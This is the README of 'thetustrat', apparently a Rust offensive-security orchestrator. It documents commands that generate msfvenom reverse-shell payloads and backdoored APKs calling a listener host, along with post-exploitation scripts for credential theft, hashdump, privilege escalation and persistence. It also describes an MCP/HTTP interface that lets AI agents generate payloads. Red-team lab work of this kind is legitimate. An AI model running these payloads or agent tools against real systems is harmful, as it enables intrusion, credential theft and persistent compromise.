# thetustrat

![Rust](https://img.shields.io/badge/Rust-1.90%2B-orange?logo=rust&logoColor=white)
![Tests](https://img.shields.io/badge/tests-106%20passed-brightgreen)
![Clippy](https://img.shields.io/badge/clippy-0%20warnings-brightgreen)
![Stage](https://img.shields.io/badge/Stage-Fase%202--4%20en%20curso-yellow)
![License](https://img.shields.io/badge/Legacy-TheFatRat%20GPL--3.0-blue)

**Un orquestador de herramientas ofensivas que falla rápido y con contexto, o entrega un artefacto verificado. Nunca un falso éxito.**

`thetustrat` es la reescritura en Rust de la idea de [TheFatRat](https://github.com/Screetsec/TheFatRat) (bash, congelado en 2022): generar payloads con `msfvenom`, empaquetarlos, levantar listeners y automatizar la post-explotación. No es un port 1:1 — es una herramienta nueva que conserva los flujos útiles y descarta lo que ya no funciona.

> **Solo para laboratorio autorizado.** El uso contra sistemas sin consentimiento mutuo previo es ilegal. Los autores no se hacen responsables de su mal uso. El binario **nunca ejecuta** lo que genera: produce artefactos y scripts, y los verifica sin correrlos.

---

## Por qué existir, siendo honestos

TheFatRat moría por cuatro motivos, y ninguno era "falta de payloads":

| Problema del legacy | Qué hace `thetustrat` |
|---|---|
| Errores tragados (`>>$log 2>&1` y sigue) | Cada proceso externo devuelve éxito verificado o un error estructurado con comando exacto, cola de stderr y pista de arreglo |
| "Done!" con archivos de 0 bytes | Post-condiciones por artefacto: magic bytes (`MZ`/`PE\0\0`, ELF, ZIP, Mach-O), tamaño, SHA-256, firmante del APK |
| Variables sin comillar, temporales predecibles | Specs tipadas que validan en la frontera; runs aislados en `tempdir` con rename atómico |
| Toolchain bundleado y viejo | `doctor` valida versión mínima, ruta absoluta pineada y permisos; nada bundleado en el repo |

**Lo que Rust no arregla:** el valor real sigue estando en msfvenom, apktool, Flutter y mingw. No hay evasión que valga — MMX/chainxor no superan un EDR moderno; son fiabilidad y reproducibilidad de build, nada más. Si buscas "más potencia ofensiva", este no es tu proyecto.

## Comparativa con TheFatRat 1.9.8

| Capacidad | TheFatRat (bash) | thetustrat |
|---|---|---|
| Plataforma del host | Linux (Kali) | macOS · Linux · Windows (binario único) |
| Payloads msfvenom | Menú interactivo | 11 rutas cerradas, `--dry-run`, `--json` |
| APK | Inyección smali (rompe con split APKs / firma v2-v3) | Carrier Flutter firmado con keystore propia, cert ≠ debug key |
| Ejecutables Windows | 1,100 líneas de `echo >> file.c` | Templates C++ reales, flags reproducibles, cross mingw o MSVC vía `vswhere` |
| Listeners | `.rc` + menú | `.rc` validado, `--launch` solo CLI, `--autorun` de post-explotación |
| Post-explotación | 5 scripts con módulos borrados de Metasploit | 13 scripts con módulos verificados en master a 2026-12-01 |
| Encoders | Cadenas shikata aleatorias sin tests | `mmx` y `chainxor` en Rust con 20 tests y contrato de decoder documentado |
| Errores | Logs enterrados | Códigos estables serializables + agente MCP autocorregible |
| Agente | — | Servidor MCP (`rmcp`) sobre el mismo core (feature `mcp`) |
| Procedencia | — | `runs/<id>/manifest.json`: params, versiones, SHA-256, timestamp |

## Instalación

Requisitos: Rust 1.90+ (`rustup`). Las herramientas externas las valida `doctor`, no las instala el build.

```bash
git clone <este repo> && cd thethetustrat
cargo build --release            # → target/release/thetustrat
cargo test                       # 98 tests, sin red ni msfvenom real
```

Después diagnostica el entorno (sale con código 1 si algo falta):

```bash
thetustrat doctor                    # presencia + permisos + versión mínima de cada tool
thetustrat doctor --fix              # instala lo que tools.toml pinea (SHA-256) o imprime el comando exacto
thetustrat doctor --tool msfvenom    # solo una herramienta
```

`THETUSTRAT_HOME` (por defecto `~/.local/share/thetustrat`) guarda toolchain pineado, config y outputs. Nada toca el sistema ni pide root.

## Uso

Todas las rutas soportan `--dry-run` (imprimen el argv exacto sin ejecutar nada) y `--json` (salida máquina; errores por stderr con código estable).

### Payloads (`payload`)

```bash
thetustrat payload windows_x64_exe --lhost 10.0.0.5 --lport 4444 --out shell.exe
thetustrat payload linux_x64_elf   --lhost 10.0.0.5 --lport 4444 --encoder x86/xor_dynamic
thetustrat payload web_php         --lhost lab.example --lport 8080 --dry-run
thetustrat payload --lhost 10.0.0.5 --lport 4444 android_apk_raw --json
```

Rutas: `windows_x64_exe` · `windows_x86_exe` · `linux_x64_elf` · `android_apk_raw` · `osx_macho` · `web_php` · `web_jsp` · `web_war` · `cmd_sh` · `cmd_pl` · `cmd_py`. La tabla (payload, arch, formato, tipo de verificación) vive en un único sitio: `src/spec.rs`.

### Listeners (`listen`)

```bash
thetustrat listen windows_x64_exe --lhost 10.0.0.5 --lport 4444           # escribe <output_dir>/listeners/<name>.rc
thetustrat listen web_php --lhost 10.0.0.5 --lport 8080 --launch           # además corre msfconsole -q -r (solo CLI)
thetustrat listen windows_x64_exe --lhost 10.0.0.5 --lport 4444 --autorun recon
```

El `.rc` se renderiza con valores ya validados: un `\n` dentro de un valor sería un `!cmd` en msfconsole, así que CR/LF/NUL, espacios y prefijo `-`/`!` se rechazan en la frontera. `run -z` (no `exploit -j`) es deliberado: en modo script, `-j` mataría el handler al salir.

### Post-explotación (`post`)

Scripts `.rc` para una sesión Meterpreter existente. La única entrada que llega a msfconsole es un **id de sesión numérico**, una dirección de listener ya validada y una IP de DC; nada libre.

```bash
thetustrat post recon --session 2 --dry-run
thetustrat post privesc-linux --lhost 10.0.0.5 --lport 4444 --session 2
thetustrat post privesc-windows --lhost 10.0.0.5 --lport 4444 --rhosts 10.0.0.10 --session 2
msfconsole -q -r ~/.local/share/thetustrat/output/post/recon.rc
```

Catálogo (verificado contra `rapid7/metasploit-framework` master, 2026-12-01):

| Script | Plataforma | Intrusivo | Requiere | Qué hace |
|---|---|---|---|---|
| `sysinfo` | multi | no | — | `sysinfo`, `getuid`, `getpid`, `env` |
| `recon` | Windows | no | — | VM, usuarios, apps, Chrome/IE, shares, dominios, dispositivos, USB, LNK, SNMP |
| `network` | Windows | no | — | `netstat`/`arp`/`route`, `arp_scanner`, `ping_sweep` |
| `privesc` | multi | no | — | `getsystem` + `local_exploit_suggester` |
| `privesc-linux` | Linux | **sí** | `--lhost --lport` | sugerencias + `exploit/linux/local/cve_2026_46300_fragnesia` (LPE kernel 2026) |
| `privesc-windows` | Windows | **sí** | `--lhost --lport --rhosts` | sugerencias + `exploit/windows/local/ntlm_relay_2_self` (relay a DC → SYSTEM) |
| `migrate` | Windows | no | — | `post/windows/manage/priv_migrate` (sin el frágil `migrate -n wininit.exe`) |
| `credentials` | multi | no | — | Firefox, FileZilla, SSH, ecryptfs, `credential_collector`, autologon, WinSCP, Outlook |
| `hashdump` | multi | no | — | `smart_hashdump` (Windows) + `hashdump` (Linux) |
| `linux-recon` | Linux | no | — | VM, `enum_system`, `enum_network`, `enum_configs` |
| `persist-telemetry` | Windows | **sí** | `--lhost --lport` | `exploit/windows/persistence/telemetry` (tarea CompatTelRunner, SYSTEM) |
| `persist-bits` | Windows | **sí** | `--lhost --lport` | `exploit/windows/persistence/bits` |
| `persist-powershell` | Windows | **sí** | `--lhost --lport` | `exploit/windows/persistence/powershell_profile` |

Los módulos con payload corren con `run -j` para no bloquear la consola. Se excluyeron a propósito módulos que **ya no existen** en master (`killfw`, `credential_collector` en su ruta vieja, `env_env`, `enum_patches`) y `pidgin_cred` (app muerta).

### Compilar ejecutables Windows (`build`)

```bash
thetustrat build --target windows-x64-gnu --shellcode sc.bin --dry-run
thetustrat build --target windows-x86-gnu --shellcode sc.bin --encoder mmx       # x86-only
thetustrat build --target windows-x64-msvc --shellcode sc.bin                     # solo en host Windows
```

Flags reproducibles (`-Os -s --gc-sections -static-libgcc -static-libstdc++ --no-insert-timestamp -ffile-prefix-map`) → mismo input, mismo SHA-256. Verificación PE sin ejecutar: `MZ` → `PE\0\0` en `0x3c`, `Machine/Magic` coherente con el target. `x64 + mmx` es un error claro, no un build roto.

### Carrier Android (`apk`)

```bash
export THETUSTRAT_KEYSTORE_PASS='...'
thetustrat apk --lhost 10.0.0.5 --lport 4444 --keystore ~/.config/thetustrat/carrier.jks --ks-alias carrier
```

Genera el payload, lo empaqueta en un proyecto Flutter 3.50.1 (Gradle 9.5.0 + AGP 9.3.1 + SDK 36 + JDK 17 pineados), firma con **tu** keystore y verifica: `apksigner verify` v2+v3, certificado ≠ debug key, `zipalign -P 16`, `aapt2 dump badging`, JAR del payload con SHA-256 coincidente. Las contraseñas viajan **solo por variables de entorno**; un test falla si alguna vez aparece `pass:` en un argv.

### Utilidades

```bash
thetustrat verify shell.exe          # tipo por magic bytes, bytes, SHA-256, cabecera PE (offset, machine, arch)
thetustrat pump sc.bin --target 1048576 --max 268435456
thetustrat config                    # configuración efectiva (TOML)
```

Cada artefacto publicado se registra en `runs/<id>/manifest.json` (parámetros, versiones de tools, SHA-256, timestamp): cadena de custodia para el informe del engagement y forma de comprobar idempotencia sin re-ejecutar.

## Arquitectura

```
src/
  main.rs / commands.rs / cli.rs   parseo, handlers, presentación (único sitio que imprime)
  spec.rs        rutas cerradas → payload/arch/formato; Lhost RFC 1123; deny_unknown_fields
  exec.rs        runner ÚNICO: tokio::process, process_group, timeout → kill de grupo,
                 env_clear + PATH sintético, cwd=tempdir, stdout/stderr leídos en concurrente
  verify.rs      post-condiciones por tipo de artefacto
  tools.rs       tools.toml embebido (include_str!), resolución absoluta, versión mínima
  msfvenom.rs    adapter spec → argv; generate + verify + publish atómico
  listener.rs    .rc renderizado con validación anti-inyección; AutoRunScript
  post.rs        catálogo de post-explotación; líneas fijas + parámetros tipados
  cpp.rs         templates C++ + encoders; mingw / MSVC (vswhere)
  flutter.rs     carrier Flutter, pins, sign+verify
  apk.rs         fachada flutter | apktool
  doctor.rs      checks por versión + --fix
  manifest.rs    procedencia por run
  mmx.rs         encoder XOR por qwords (8 tests)
  chainxor.rs    XOR encadenado con difusión, semilla, badchars (12 tests)
  pump.rs        pumper std puro, atómico (7 tests)
  mcp.rs         servidor MCP sobre el mismo core (feature `mcp`)
  http.rs        axum: MCP Streamable HTTP + API JSON /v1, gate de token/loopback (feature `http`)
templates/       listener.rc.j2, cpp/*, flutter_carrier/**
lab/             Dockerfile Kali + Metasploit pineado, compose; E2E `--ignored`
```

Reglas que sostienen el diseño: nada imprime por debajo del límite CLI (pureza de stdio para MCP); un solo dueño de la ejecución de procesos; sin `trait Adapter` hasta que exista un segundo generador real; `#![forbid(unsafe_code)]`; archivos ≤ 400 líneas.

## Modelo de seguridad

- **Frontera MCP/CLI → spec**: enums cerrados, `u16`, RFC 1123 estricto, rechazo de `\r\n\0`, prefijo `-` (argument injection) y `..`/separadores en nombres de salida.
- **Spec → argv**: arrays, nunca `sh -c`. Escapado contextual en templates.
- **Toolchain**: ruta absoluta canonicalizada, ownership + `mode & 0o022 == 0`, descargas con SHA-256, `tools.toml` embebido en el binario.
- **Secretos**: keystores fuera del repo, `--ks-pass env:`/archivo 0600, redactor de argv/stderr antes de logs y respuestas.
- **MCP nunca ejecuta**: sin `msfconsole`, sin `doctor --fix`, sin `pump`; salidas confinadas (canonicalize + `O_NOFOLLOW`); semáforo de builds.
- **Limitaciones declaradas**: roundtrips reales (decodificar y correr un payload) solo en `lab/` o VM de laboratorio; CI nunca ejecuta artefactos.

## Laboratorio

```bash
docker compose -f lab/compose.yml run --rm lab cargo test -- --ignored --nocapture
```

Construye una imagen Kali con Metasploit y mingw pineados y corre los E2E que necesitan `msfvenom` real. Sin red (`network_mode: none`).

## MCP y API HTTP (axum)

El mismo core se sirve de dos formas, siempre bajo las mismas reglas (nunca ejecuta artefactos):

```bash
thetustrat mcp                              # stdio, para opencode/Claude Desktop (feature `mcp`)
thetustrat serve --addr 127.0.0.1:8787      # axum: MCP Streamable HTTP en /mcp + API JSON en /v1 (feature `http`)
THETUSTRAT_HTTP_TOKEN=... thetustrat serve --addr 0.0.0.0:8787   # fuera de loopback exige token
```

| Método | Ruta | Body | Devuelve |
|---|---|---|---|
| GET | `/health` | — | `{ ok, name, version }` |
| GET | `/v1/payloads` | — | tabla de rutas (la misma de `spec.rs`) |
| GET | `/v1/doctor` | — | reporte de herramientas (solo lectura) |
| POST | `/v1/payload` | `{ route, lhost, lport, encoder?, out? }` | artefacto verificado con SHA-256 |
| POST | `/v1/listener` | `{ route, lhost, lport, name }` | `.rc` escrito (nunca lanza msfconsole) |
| POST | `/v1/post` | `{ script, session?, lhost?, lport?, rhosts? }` | `.rc` de post-explotación + contenido |
| POST | `/v1/apk` | `{ lhost, lport, keystore, ks_alias, store_pass_env?, key_pass_env?, out? }` | APK firmado y verificado |
| POST | `/mcp` | JSON-RPC | MCP Streamable HTTP: `doctor`, `list_payloads`, `generate_payload`, `create_listener`, `backdoor_apk` |

Seguridad del front end: campos desconocidos se rechazan (`deny_unknown_fields`), sin token solo se permite bind a loopback y se rechaza cualquier bind externo sin `THETUSTRAT_HTTP_TOKEN`, `Host` allowlist contra DNS rebinding, semáforo de 2 builds concurrentes, errores con `code` estable para que un agente se autocorrija. Las contraseñas de keystore **nunca** viajan en el body: solo el nombre de la variable de entorno.

Complementario al plugin MCP oficial de msfconsole (`load mcp`), que opera dentro de una consola en marcha.

## Hoja de ruta

- [x] Fase 0-1: diagnóstico, fundación, 62 tests
- [x] Fase 2: listener, manifest, `doctor --fix`, `verify`, pump CLI, carrier Flutter
- [x] Fase 3: `build cpp`, `mmx`, `chainxor`, post-explotación actualizada a 2026
- [x] Fase 4: servidor MCP stdio + axum (`/mcp` Streamable HTTP, `/v1` JSON) — 106 tests con `--features http`
- [ ] Skill de opencode (`skills/thetustrat/SKILL.md`)
- [ ] Rutas apktool-injection, adapter Sliver/Donut (aquí nace el `trait Adapter` si hace falta)
- [ ] Flags msfvenom pendientes: `-b` badchars, `-i` iteraciones, `-n` nopsled; perfiles HTTP maleables de 6.5

## Créditos y licencia

Idea y flujos originales: **TheFatRat** por Edo Maland ~ @screetsec (GPL-3.0). Los planes y revisiones multi-agente que llevaron a este diseño están en `PLAN.md` y `reviews/`. Metasploit es un proyecto de Rapid7; Flutter, de Google. Todo el código de `thetustrat` es nuevo.
